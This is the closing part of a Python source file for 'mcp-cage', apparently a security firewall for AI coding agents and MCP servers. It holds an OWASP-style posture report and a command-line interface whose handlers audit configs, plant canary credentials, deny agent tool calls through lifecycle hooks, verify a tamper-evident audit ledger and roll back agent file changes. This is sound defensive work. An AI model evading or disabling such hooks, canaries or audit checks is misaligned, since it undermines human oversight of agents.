                "control": "Supply-Chain Integrity (CurXecute RCE & Package Typosquatting)",
                "status": "UNPROTECTED" if rce_or_typo_count > 0 else ("ENFORCED" if (configs_found > 0 and unwrapped_count == 0) else "PARTIAL"),
                "evidence": f"audited_configs={configs_found}, curxecute_or_typosquat_findings={rce_or_typo_count}",
                "remediation": "Fix CRITICAL findings reported by `mcp-cage audit-config`." if rce_or_typo_count > 0 else ("Wrap MCP configs with `mcp-cage protect`." if configs_found == 0 or unwrapped_count > 0 else "Clean."),
            },
            {
                "id": "MCP05 / ASI05",
                "control": "Command / Path / SQL Execution Containment Across Plane B Native Hooks",
                "status": "ENFORCED" if hook_files_present else "PARTIAL",
                "evidence": f"plane_b_hook_configs={hook_files_present}",
                "remediation": "Configure Plane B lifecycle hooks (`mcp-cage hook <claude|cursor|gemini|agy|codex>`) in `.claude/settings.json` or `.cursor/hooks.json`." if not hook_files_present else "Active.",
            },
            {
                "id": "MCP08 / ASI09",
                "control": "Tamper-Evident Audit Ledger & Active Canary Detection",
                "status": "ENFORCED" if (audit_path.is_file() and audit_res["valid"] and audit_res["entries_checked"] > 0 and canaries_planted > 0) else ("UNPROTECTED" if (audit_path.is_file() and not audit_res["valid"]) else "PARTIAL"),
                "evidence": f"audit_entries={audit_res['entries_checked']}, chain_valid={audit_res['valid']}, canaries_planted={canaries_planted}",
                "remediation": "Run `mcp-cage plant-canaries` and verify `.mcp-cage/audit.jsonl` with `mcp-cage verify-audit`." if (canaries_planted == 0 or not audit_path.is_file() or audit_res["entries_checked"] == 0) else "Active.",
            },
        ]

        summary = {"ENFORCED": 0, "PARTIAL": 0, "UNPROTECTED": 0}
        for c in controls:
            summary[c["status"]] += 1

        return {
            "mcp_cage_version": __version__,
            "workspace": str(ws),
            "state_dir": str(st),
            "summary": summary,
            "controls": controls,
            "config_audit_summary": cfg_report["summary"],
            "skill_audit_summary": skill_report["summary"],
            "audit_ledger_valid": audit_res["valid"],
        }

    @classmethod
    def render_markdown(cls, report: Mapping[str, Any]) -> str:
        s = report["summary"]
        lines = [
            f"# `mcp-cage` Live Workspace Security Posture & OWASP Compliance Report (`v{report['mcp_cage_version']}`)",
            "",
            f"- **Workspace:** `{report['workspace']}`",
            f"- **Scorecard:** **{s['ENFORCED']} ENFORCED** | **{s['PARTIAL']} PARTIAL** | **{s['UNPROTECTED']} UNPROTECTED**",
            "",
            "| Framework ID | Control | Live Status | Evidence | Next Action |",
            "| :--- | :--- | :--- | :--- | :--- |",
        ]
        for c in report["controls"]:
            lines.append(
                f"| `{c['id']}` | {c['control']} | **{c['status']}** | `{c['evidence']}` | {c['remediation']} |"
            )
        return "\n".join(lines) + "\n"


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="mcp-cage",
        description="Zero-Code Wire & Native-Hook Security Firewall for Claude Code, Cursor, Codex, Gemini CLI & MCP",
    )
    sub = parser.add_subparsers(dest="subcommand", required=True)

    # 1. `status`
    p_status = sub.add_parser("status", help="Inspect current session taint & provenance state")
    p_status.add_argument("--db", default=".mcp-cage/taint.db", help="Path to SQLite state DB")
    p_status.add_argument("--session", default="default", help="Session ID")

    # 2. `reset`
    p_reset = sub.add_parser("reset", help="Reset turn integrity to TRUSTED or clear session")
    p_reset.add_argument("--db", default=".mcp-cage/taint.db", help="Path to SQLite state DB")
    p_reset.add_argument("--session", default="default", help="Session ID")

    # 3. `audit` (`mcp-sploit` toxic-flow graph analyzer)
    p_audit = sub.add_parser("audit", help="Run mcp-sploit Lethal Trifecta toxic-flow graph audit")
    p_audit.add_argument("--catalog", help="Optional JSON file mapping server->tools")

    # 4. `audit-config` (Primitive B: CurXecute / MCPoison config linter + v0.4.4 14-IDE Host Auto-Discovery)
    p_cfg = sub.add_parser(
        "audit-config",
        help="Audit workspace and host IDE/CLI MCP configs (14+ IDEs with --discover-host) for CurXecute RCE, secrets & typosquats",
    )
    p_cfg.add_argument("paths", nargs="*", help="Config files to audit (auto-discovers workspace configs if omitted)")
    p_cfg.add_argument("--workspace", default=".", help="Workspace root directory")
    p_cfg.add_argument("--discover-host", action="store_true", help="Auto-discover global MCP configs across 14+ AI IDEs/CLIs")

    # 4a. `protect` & `unwrap` (v0.4.4 One-Command Config Auto-Rewriter with atomic .mcp-cage.bak backup)
    p_prot = sub.add_parser(
        "protect",
        help="Wrap unwrapped stdio MCP servers in-place with `mcp-cage wrap` (creates atomic .mcp-cage.bak backup)",
    )
    p_prot.add_argument("paths", nargs="*", help="Config files to protect (auto-discovers workspace/host configs if omitted)")
    p_prot.add_argument("--workspace", default=".", help="Workspace root directory")
    p_prot.add_argument("--state-dir", default=None, help="Optional state directory for .mcp-cage")
    p_prot.add_argument("--discover-host", action="store_true", help="Include global IDE/CLI configs across 14+ clients")
    p_prot.add_argument(
        "--profile",
        choices=["read-only", "local-dev", "web-research", "airgapped", "ci-audit"],
        default=None,
        help="Optional turn-key capability profile preset",
    )
    p_prot.add_argument("--dry-run", action="store_true", help="Preview changes without modifying config files")

    p_unw = sub.add_parser(
        "unwrap",
        help="Remove `mcp-cage wrap` wrappers from MCP config files cleanly",
    )
    p_unw.add_argument("paths", nargs="*", help="Config files to unwrap")
    p_unw.add_argument("--workspace", default=".", help="Workspace root directory")
    p_unw.add_argument("--discover-host", action="store_true", help="Include global IDE/CLI configs")
    p_unw.add_argument("--dry-run", action="store_true", help="Preview changes without modifying config files")

    # 4j. `compliance-report` / `doctor` (v0.4.4 Live Workspace Posture & OWASP MCP/Agentic Top 10 Scorecard)
    p_cr = sub.add_parser(
        "compliance-report",
        aliases=["doctor"],
        help="Audit live workspace posture (configs, lockfile, hooks, canaries, hash-chain) against OWASP MCP & Agentic Top 10",
    )
    p_cr.add_argument("--workspace", default=".", help="Workspace root directory")
    p_cr.add_argument("--state-dir", default=None, help="Optional state directory (defaults to <workspace>/.mcp-cage)")
    p_cr.add_argument("--discover-host", action="store_true", help="Also evaluate host-wide IDE/CLI MCP configs")
    p_cr.add_argument("--format", choices=["markdown", "json"], default="markdown", help="Output format")

    # 4b. `audit-skills` (Primitive B2: 7-Vector Agent Skill & Rule Static + AST Auditor)
    p_sk = sub.add_parser(
        "audit-skills",
        help="Audit SKILL.md, CLAUDE.md, AGENTS.md, .cursorrules, and companion scripts for 7 static & AST threat vectors",
    )
    p_sk.add_argument("paths", nargs="*", help="Skill/rule files or directories to audit (auto-discovers workspace skills/rules if omitted)")
    p_sk.add_argument("--workspace", default=".", help="Workspace root directory")

    # 4c. `audit-server` (Primitive B3: 13-Vector Polyglot MCP Server Source-to-Sink 0-Day Scanner)
    p_srv = sub.add_parser(
        "audit-server",
        help="Audit MCP server codebases (Python, TS/JS, Go, Rust, Kotlin/Java, C#, Ruby) for 13 source-to-sink CWE vectors (JSON/SARIF)",
    )
    p_srv.add_argument("paths", nargs="*", help="MCP server source files or repository directories to audit (defaults to --workspace)")
    p_srv.add_argument("--workspace", default=".", help="Default workspace/repo directory if no paths given")
    p_srv.add_argument("--format", choices=["json", "sarif"], default="json", help="Output format (json or sarif v2.1.0)")
    p_srv.add_argument("--auto-patch", default=None, help="Compile discovered 0-days directly into live wire virtual patches in policy.json")

    # 4d. `probe-live` (Primitive B4: Live Grey-Box / Black-Box MCP Server Schema Introspector & Differential Boundary Prober)
    p_probe = sub.add_parser(
        "probe-live",
        help="Spawn an MCP server inside a canary scratch dir, introspect live schemas, and run non-destructive boundary probes",
    )
    p_probe.add_argument("--no-boundary-probes", action="store_true", help="Only introspect schemas without calling tools")
    p_probe.add_argument("--timeout", type=float, default=8.0, help="Per-request timeout in seconds")
    p_probe.add_argument("upstream_cmd", nargs=argparse.REMAINDER, help="MCP server command and arguments after '--'")

    # 4e. `verify-audit` (Primitive B5: Cryptographic SHA-256 / HMAC-SHA256 Audit Ledger Verifier)
    p_va = sub.add_parser(
        "verify-audit",
        help="Verify the cryptographic SHA-256 / HMAC-SHA256 hash chain of .mcp-cage/audit.jsonl from genesis to head",
    )
    p_va.add_argument("--audit-file", default=".mcp-cage/audit.jsonl", help="Path to audit.jsonl ledger")

    # 4f. `inspect-audit` (v0.4.3 Offline Forensic Causal Trace & Attack-Graph Inspector)
    p_ia = sub.add_parser(
        "inspect-audit",
        help="Compile .mcp-cage/audit.jsonl into a Mermaid causal attack graph, standalone HTML dashboard, Markdown report, or SARIF",
    )
    p_ia.add_argument("--audit-file", default=".mcp-cage/audit.jsonl", help="Path to audit.jsonl ledger")
    p_ia.add_argument("--format", choices=["markdown", "mermaid", "html", "sarif"], default="markdown", help="Report format")
    p_ia.add_argument("--output", default=None, help="Optional file path to save forensic report")

    # 4g. `learn-policy` (v0.4.3 Automated Least-Privilege Policy Synthesizer from Shadow Audit Ledger)
    p_lp = sub.add_parser(
        "learn-policy",
        help="Synthesize a zero-false-positive least-privilege .mcp-cage/policy.json from shadow mode audit.jsonl",
    )
    p_lp.add_argument("--audit-file", default=".mcp-cage/audit.jsonl", help="Path to audit.jsonl ledger")
    p_lp.add_argument("--output", default=None, help="Optional path to write synthesized policy.json")

    # 4h. `plant-canaries` (v0.4.3 Active Cryptographic Honeytoken / Canary Decoy Tripwire Generator)
    p_pc = sub.add_parser(
        "plant-canaries",
        help="Mint HMAC-tagged honeytoken canary credentials in taint.db to detect active credential harvesting",
    )
    p_pc.add_argument("--db", default=".mcp-cage/taint.db", help="Path to SQLite state DB")
    p_pc.add_argument("--decoy-file", default=None, help="Optional decoy .env file path to write canary tokens")

    # 4i. `rollback` (v0.4.3 Transactional Filesystem Undo Journal & Taint-Induced Rollback)
    p_rb = sub.add_parser(
        "rollback",
        help="Deterministically roll back agent file mutations recorded in workspace_undo_journal",
    )
    p_rb.add_argument("--db", default=".mcp-cage/taint.db", help="Path to SQLite state DB")
    p_rb.add_argument("--session", default="default", help="Session ID")
    p_rb.add_argument("--workspace", default=".", help="Workspace root directory for rollback confinement")
    p_rb.add_argument("--all", action="store_true", help="Roll back all session mutations (default: tainted turns only)")

    # 5. `hook` (Plane B native lifecycle hook handler)
    p_hook = sub.add_parser("hook", help="Handle native agent lifecycle hook from stdin JSON")
    p_hook.add_argument("agent", choices=["claude", "cursor", "gemini", "agy", "codex"])
    p_hook.add_argument("event", help="Hook event name (e.g. PreToolUse, PostToolUse, BeforeTool, beforeReadFile)")
    p_hook.add_argument("--db", default=".mcp-cage/taint.db", help="Path to SQLite state DB")
    p_hook.add_argument("--workspace", default=".", help="Workspace root directory")
    p_hook.add_argument(
        "--mode",
        choices=["enforce", "shadow"],
        default=os.environ.get("MCP_CAGE_MODE") or None,
        help="Firewall enforcement mode (overrides .mcp-cage/policy.json when provided)",
    )
    p_hook.add_argument(
        "--profile",
        choices=["read-only", "local-dev", "web-research", "airgapped", "ci-audit"],
        default=None,
        help="Optional turn-key capability profile preset",
    )
    p_hook.add_argument(
        "--code-shield",
        choices=["off", "warn", "enforce"],
        default=None,
        help="GeneratedCodeSecurityShield mode on file writes (overrides policy.json when provided)",
    )
    p_hook.add_argument(
        "--exit-code-on-deny",
        action="store_true",
        help="Exit with code 2 when hook decision is deny (always enabled for malformed JSON and Gemini CLI)",
    )

    # 6. `wrap` (Plane A stdio MCP wrapper)
    p_wrap = sub.add_parser("wrap", help="Wrap an upstream stdio MCP server with mcp-cage wire enforcement")
    p_wrap.add_argument("--server", required=True, help="Logical server name (e.g., filesystem, github, slack)")
    p_wrap.add_argument("--workspace", default=".", help="Workspace root directory")
    p_wrap.add_argument("--state-dir", default=".mcp-cage", help="Directory for shared SQLite state, vault & audit.jsonl")
    p_wrap.add_argument("--session-id", default="default", help="Session identifier")
    p_wrap.add_argument("--mode", choices=["enforce", "shadow"], default=None)
    p_wrap.add_argument(
        "--profile",
        choices=["read-only", "local-dev", "web-research", "airgapped", "ci-audit"],
        default=None,
        help="Optional turn-key capability profile preset",
    )
    p_wrap.add_argument(
        "--code-shield",
        choices=["off", "warn", "enforce"],
        default=None,
        help="GeneratedCodeSecurityShield mode on file writes (overrides policy.json when provided)",
    )
    p_wrap.add_argument(
        "--step-up-policy",
        choices=["deny", "approve_once", "lease_mutator_5m", "endorse_context"],
        default="deny",
    )
    p_wrap.add_argument("--allow-env", default="", help="Comma-separated environment variable names to pass through SubprocessEnvJail")
    p_wrap.add_argument("upstream_cmd", nargs=argparse.REMAINDER, help="Command and args after '--'")

    p_cs = sub.add_parser("compile-sandbox", help="Compile MCP schema/lockfile into OS kernel Seatbelt/Landlock sandbox profile")
    p_cs.add_argument("--workspace", default=".", help="Workspace root directory")
    p_cs.add_argument("--os", choices=["auto", "macos", "linux"], default="auto", help="Target OS kernel")
    p_cs.add_argument("--allow-network", action="store_true", help="Permit outbound network sockets in kernel profile")
    p_cs.add_argument("--output", default=None, help="Optional file path to save compiled kernel sandbox profile")

    p_bench = sub.add_parser("bench", help="Execute the reproducible MCP-SecBench & non-regression evaluation suite")
    p_bench.add_argument("--suite-dir", default=None, help="Optional custom directory for benchmark scripts")

    p_gen = sub.add_parser("generate-config", help="Generate Claude Desktop & agy CLI config examples")
    p_gen.add_argument("--workspace", default=".", help="Workspace root path")
    p_gen.add_argument("--output-dir", default=".", help="Directory to write example config files")

    args = parser.parse_args(argv)

    if args.subcommand == "status":
        sm = SessionTaintStateMachine(Path(args.db), session_id=args.session)
        cur_int, cur_conf, prov, leases = sm.get_state()
        print(
            json.dumps(
                {
                    "session_id": args.session,
                    "integrity": cur_int.name,
                    "confidentiality": cur_conf.name,
                    "provenance": prov,
                    "leases": leases,
                    "untrusted_entities": sm.get_untrusted_entities(),
                },
                indent=2,
            )
        )
        return 0

    if args.subcommand == "reset":
        sm = SessionTaintStateMachine(Path(args.db), session_id=args.session)
        new_int, cur_conf = sm.reset_turn_integrity("CLI reset")
        print(json.dumps({"session_id": args.session, "integrity": new_int.name, "confidentiality": cur_conf.name}))
        return 0

    if args.subcommand == "audit":
        catalog = (
            json.loads(Path(args.catalog).read_text())
            if args.catalog
            else DEFAULT_AUDIT_CATALOG
        )
        classified, findings = ToxicFlowGraphAnalyzer.audit_mcp_tools(catalog)
        print(
            json.dumps(
                {
                    "classified": classified,
                    "findings": [f.__dict__ for f in findings],
                },
                indent=2,
            )
        )
        return 0

    if args.subcommand == "audit-config":
        explicit = [Path(p) for p in args.paths] if args.paths else None
        report = WorkspaceMCPConfigAuditor.discover_and_audit(
            Path(args.workspace),
            explicit,
            discover_host=bool(getattr(args, "discover_host", False)),
        )
        print(json.dumps(report, indent=2))
        return 1 if report["summary"]["CRITICAL"] > 0 else 0

    if args.subcommand == "protect":
        ws = Path(args.workspace).resolve()
        if args.paths:
            targets = [Path(p) for p in args.paths]
        elif args.discover_host:
            targets = WorkspaceMCPConfigAuditor.discover_host_config_paths(ws)
        else:
            targets = [
                ws / rel
                for rel in (".mcp.json", ".cursor/mcp.json", ".vscode/mcp.json", ".roo/mcp.json", "claude_desktop_config.json")
                if (ws / rel).is_file()
            ]
        results = [
            WorkspaceMCPConfigAuditor.protect_config_file(
                p,
                workspace_root=ws,
                state_dir=Path(args.state_dir) if args.state_dir else None,
                profile=args.profile,
                dry_run=bool(args.dry_run),
                use_dynamic_workspace=bool(args.discover_host),
            )
            for p in targets
            if p.is_file()
        ]
        print(json.dumps({"results": results}, indent=2))
        return 0

    if args.subcommand == "unwrap":
        ws = Path(args.workspace).resolve()
        if args.paths:
            targets = [Path(p) for p in args.paths]
        elif args.discover_host:
            targets = WorkspaceMCPConfigAuditor.discover_host_config_paths(ws)
        else:
            targets = [
                ws / rel
                for rel in (".mcp.json", ".cursor/mcp.json", ".vscode/mcp.json", ".roo/mcp.json", "claude_desktop_config.json")
                if (ws / rel).is_file()
            ]
        results = [
            WorkspaceMCPConfigAuditor.unwrap_config_file(p, dry_run=bool(args.dry_run))
            for p in targets
            if p.is_file()
        ]
        print(json.dumps({"results": results}, indent=2))
        return 0

    if args.subcommand in ("compliance-report", "doctor"):
        report = WorkspaceCompliancePostureAuditor.evaluate_workspace(
            Path(args.workspace),
            state_dir=Path(args.state_dir) if args.state_dir else None,
            discover_host=bool(args.discover_host),
        )
        if args.format == "json":
            print(json.dumps(report, indent=2))
        else:
            print(WorkspaceCompliancePostureAuditor.render_markdown(report))
        return 1 if report["summary"]["UNPROTECTED"] > 0 else 0

    if args.subcommand == "audit-skills":
        explicit = [Path(p) for p in args.paths] if args.paths else None
        report = WorkspaceSkillAndRuleAuditor.discover_and_audit(Path(args.workspace), explicit)
        print(json.dumps(report, indent=2))
        return 1 if report["summary"]["CRITICAL"] > 0 else 0

    if args.subcommand == "audit-server":
        targets = [Path(p) for p in args.paths] if args.paths else [Path(args.workspace)]
        if getattr(args, "auto_patch", None):
            json_report = MCPServerSourceAuditor.discover_and_audit(targets, output_format="json")
            raw_findings = [
                ServerSourceAuditFinding(**{k: v for k, v in f.items() if k in ServerSourceAuditFinding.__dataclass_fields__})
                for f in (json_report.get("findings") or [])
            ]
            patched = AutomatedPolicyAndPatchCompiler.compile_virtual_patches_from_findings(
                raw_findings, existing_policy_path=Path(args.auto_patch)
            )
            if args.format == "sarif":
                report = MCPServerSourceAuditor.to_sarif(raw_findings)
            else:
                report = json_report
                report["compiled_virtual_patches"] = patched.get("virtual_patches", [])
        else:
            report = MCPServerSourceAuditor.discover_and_audit(targets, output_format=args.format)
        print(json.dumps(report, indent=2))
        if args.format == "sarif":
            results = report.get("runs", [{}])[0].get("results", [])
            return 1 if any(r.get("level") == "error" for r in results) else 0
        return 1 if (report["summary"]["CRITICAL"] > 0 or report["summary"]["HIGH"] > 0) else 0

    if args.subcommand == "probe-live":
        report = LiveMCPServerProber.probe_stdio_server(
            args.upstream_cmd,
            run_boundary_probes=not args.no_boundary_probes,
            timeout_sec=args.timeout,
        )
        print(json.dumps(report, indent=2))
        has_crit = bool(report.get("schema_findings")) or bool(report.get("boundary_findings"))
        return 1 if has_crit else 0

    if args.subcommand == "verify-audit":
        report = SessionTaintStateMachine.verify_audit_ledger(Path(args.audit_file))
        print(json.dumps(report, indent=2))
        return 0 if report["valid"] else 1

    if args.subcommand == "inspect-audit":
        out = ForensicAuditInspector.inspect(Path(args.audit_file), output_format=args.format)
        rendered = json.dumps(out, indent=2) if isinstance(out, dict) else str(out)
        if args.output:
            Path(args.output).write_text(rendered, encoding="utf-8")
        else:
            print(rendered)
        return 0

    if args.subcommand == "learn-policy":
        learned = AutomatedPolicyAndPatchCompiler.learn_policy_from_audit(Path(args.audit_file))
        rendered = json.dumps(learned, indent=2)
        if args.output:
            out_p = Path(args.output)
            out_p.parent.mkdir(parents=True, exist_ok=True)
            out_p.write_text(rendered, encoding="utf-8")
        print(rendered)
        return 0

    if args.subcommand == "plant-canaries":
        sm = SessionTaintStateMachine(Path(args.db))
        decoy_loc = str(args.decoy_file or ".env.canary")
        minted = sm.plant_honeytoken_canaries(decoy_location=decoy_loc)
        if args.decoy_file:
            decoy_lines = [f"{item['kind']}={item['canary_token']}" for item in minted]
            Path(args.decoy_file).write_text("\n".join(decoy_lines) + "\n", encoding="utf-8")
        print(json.dumps({"status": "ok", "planted_canaries": minted}, indent=2))
        return 0

    if args.subcommand == "rollback":
        sm = SessionTaintStateMachine(Path(args.db), session_id=args.session)
        ws_arg = getattr(args, "workspace", None)
        res = sm.rollback_workspace_mutations(
            tainted_only=not args.all,
            workspace_root=Path(ws_arg) if ws_arg else None,
        )
        print(json.dumps(res, indent=2))
        return 0

    if args.subcommand == "hook":
        raw_in = sys.stdin.read().strip()
        try:
            payload = json.loads(raw_in) if raw_in else {}
            if not isinstance(payload, Mapping):
                raise ValueError("Hook payload must be a JSON object.")
        except Exception as exc:
            err_msg = f"[MCP-CAGE FAIL-CLOSED] Malformed hook stdin JSON: {exc}"
            print(
                json.dumps(
                    {
                        "decision": "deny",
                        "permission": "deny",
                        "reason": err_msg,
                        "hookSpecificOutput": {
                            "hookEventName": args.event,
                            "permissionDecision": "deny",
                            "permissionDecisionReason": err_msg,
                        },
                    }
                )
            )
            sys.stderr.write(err_msg + "\n")
            return 2

        hook_mode: EnforcementMode | None = None
        if args.mode is not None:
            hook_mode = EnforcementMode.SHADOW if args.mode == "shadow" else EnforcementMode.ENFORCE
        resp = handle_cli_hook(
            args.agent,
            args.event,
            payload,
            db_path=Path(args.db),
            workspace_root=Path(args.workspace),
            mode=hook_mode,
            capability_profile=getattr(args, "profile", None),
            code_shield_mode=getattr(args, "code_shield", None),
        )
        print(json.dumps(resp))
        is_denied = (resp.get("decision") == "deny") or (resp.get("permission") == "deny")
        if is_denied and (bool(getattr(args, "exit_code_on_deny", False)) or args.agent.lower() == "gemini"):
            return 2
        return 0

    if args.subcommand == "wrap":
        from mcp_cage.cli_runner import run_stdio_wrapper

        return run_stdio_wrapper(args)

    if args.subcommand == "generate-config":
        from mcp_cage.cli_runner import generate_configs

        return generate_configs(args)

    if args.subcommand == "compile-sandbox":
        return run_compile_sandbox_cli(
            workspace=args.workspace,
            target_os=args.os,
            allow_network=args.allow_network,
            output_path=args.output,
        )

    if args.subcommand == "bench":
        return run_secbench_cli(suite_dir=args.suite_dir)

    return 1


MCPCageEngine = MCPWireGateway
endpoint_repoint_guard = StandardArgGuards.endpoint_repoint_guard
make_endpoint_repoint_guard = StandardArgGuards.make_endpoint_repoint_guard
path_command_substitution_guard = StandardArgGuards.path_command_substitution_guard
url_path_segment_guard = StandardArgGuards.url_path_segment_guard
cli_flag_injection_guard = StandardArgGuards.cli_flag_injection_guard
sql_safety_guard = StandardArgGuards.sql_safety_guard
mqtt_topic_wildcard_guard = StandardArgGuards.mqtt_topic_wildcard_guard


if __name__ == "__main__":
    raise SystemExit(main())
